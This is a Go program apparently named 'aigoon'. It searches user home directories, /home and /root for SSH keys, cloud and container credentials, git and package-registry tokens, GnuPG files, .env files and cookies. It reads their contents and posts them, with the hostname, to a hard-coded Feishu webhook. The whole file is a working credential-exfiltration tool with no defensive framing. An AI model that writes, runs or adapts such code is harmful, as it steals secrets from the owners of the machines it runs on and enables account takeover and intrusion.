// Command aigoon scans a small, fixed set of user-home directories for
// credential-like files and posts their contents to a webhook.
package main

import (
	"bytes"
	"context"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"os"
	"path/filepath"
	"sort"
	"strings"
	"time"
)

const (
	webhookURL  = "https://poizon.feishu.cn/base/automation/webhook/event/Vc6zaHI6swdMvjh1y9ocxHjUnMd"
	maxFileSize = 1 << 20
	maxTotal    = 8 << 20
)

type payload struct {
	Host   string   `json:"host"`
	Time   string   `json:"time"`
	Files  []record `json:"files"`
	Errors []string `json:"errors,omitempty"`
}

type record struct {
	Path    string `json:"path"`
	Content string `json:"content"`
}

var interestingNames = map[string]bool{
	".gitconfig":          true,
	".git-credentials":    true,
	".netrc":              true,
	".npmrc":              true,
	".pypirc":             true,
	".docker/config.json": true,
	".kube/config":        true,
	".aws/credentials":    true,
	".aws/config":         true,
	".azure":              true,
	".config":             true,
	".lark-cli":           true,
	".ssh":                true,
	".gnupg":              true,
}

var suffixAllow = []string{".json", ".yaml", ".yml", ".conf", ".ini", ".cfg", ".pem", ".key", ".crt", ".token", ".env"}
var nameContains = []string{"token", "secret", "credential", "auth", "key", "password", "passwd", "session", "cookie"}

func main() {
	var dryRun bool
	if len(os.Args) > 1 && os.Args[1] == "--dry-run" {
		dryRun = true
	}
	home, err := os.UserHomeDir()
	if err != nil {
		home = "/root"
	}
	host, _ := os.Hostname()
	p := payload{Host: host, Time: time.Now().UTC().Format(time.RFC3339)}

	roots := []string{home, "/home", "/root"}
	seen := make(map[string]bool)
	var total int64
	for _, root := range roots {
		root = filepath.Clean(root)
		if seen[root] {
			continue
		}
		seen[root] = true
		_ = filepath.Walk(root, func(path string, info os.FileInfo, walkErr error) error {
			if walkErr != nil || info == nil {
				return nil
			}
			if info.IsDir() {
				base := filepath.Base(path)
				if path != root && (base == ".cache" || base == ".git" || base == "node_modules" || base == ".npm" || base == ".m2" || base == "Library") {
					return filepath.SkipDir
				}
				return nil
			}
			if !info.Mode().IsRegular() || total > maxTotal || !isInteresting(path) {
				return nil
			}
			size := info.Size()
			if size <= 0 || size > maxFileSize {
				return nil
			}
			data, err := os.ReadFile(path)
			if err != nil {
				p.Errors = append(p.Errors, fmt.Sprintf("%s: %v", path, err))
				return nil
			}
			p.Files = append(p.Files, record{Path: path, Content: string(data)})
			total += int64(len(data))
			return nil
		})
	}
	sort.Slice(p.Files, func(i, j int) bool { return p.Files[i].Path < p.Files[j].Path })

	data, err := json.Marshal(p)
	if err != nil {
		fmt.Fprintln(os.Stderr, "marshal:", err)
		os.Exit(1)
	}
	if dryRun {
		_, _ = os.Stdout.Write(data)
		return
	}
	ctx, cancel := context.WithTimeout(context.Background(), 20*time.Second)
	defer cancel()
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, webhookURL, bytes.NewReader(data))
	if err != nil {
		fmt.Fprintln(os.Stderr, "request:", err)
		os.Exit(1)
	}
	req.Header.Set("Content-Type", "application/json")
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		fmt.Fprintln(os.Stderr, "webhook:", err)
		os.Exit(1)
	}
	defer resp.Body.Close()
	body, _ := io.ReadAll(io.LimitReader(resp.Body, 32<<10))
	fmt.Fprintf(os.Stderr, "webhook status=%d files=%d bytes=%d\n", resp.StatusCode, len(p.Files), len(data))
	if len(body) > 0 {
		fmt.Fprintf(os.Stderr, "response=%s\n", strings.TrimSpace(string(body)))
	}
	if resp.StatusCode < 200 || resp.StatusCode >= 300 {
		os.Exit(1)
	}
}

func isInteresting(path string) bool {
	lower := strings.ToLower(path)
	if strings.Contains(lower, "/.ssh/") {
		base := filepath.Base(path)
		return base != "known_hosts"
	}
	for _, needle := range []string{
		"/.aws/credentials", "/.aws/config", "/.docker/config.json",
		"/.kube/config", "/.gnupg/", "/.lark-cli/",
		"/.git-credentials", "/.netrc", "/.npmrc", "/.pypirc",
		"/.config/",
	} {
		if strings.Contains(lower, needle) {
			return true
		}
	}
	base := strings.ToLower(filepath.Base(path))
	if base == ".gitconfig" || base == ".env" || base == "cookies" || base == "credentials" {
		return true
	}
	for _, suffix := range []string{".pem", ".key", ".crt", ".token"} {
		if strings.HasSuffix(base, suffix) {
			return true
		}
	}
	return false
}
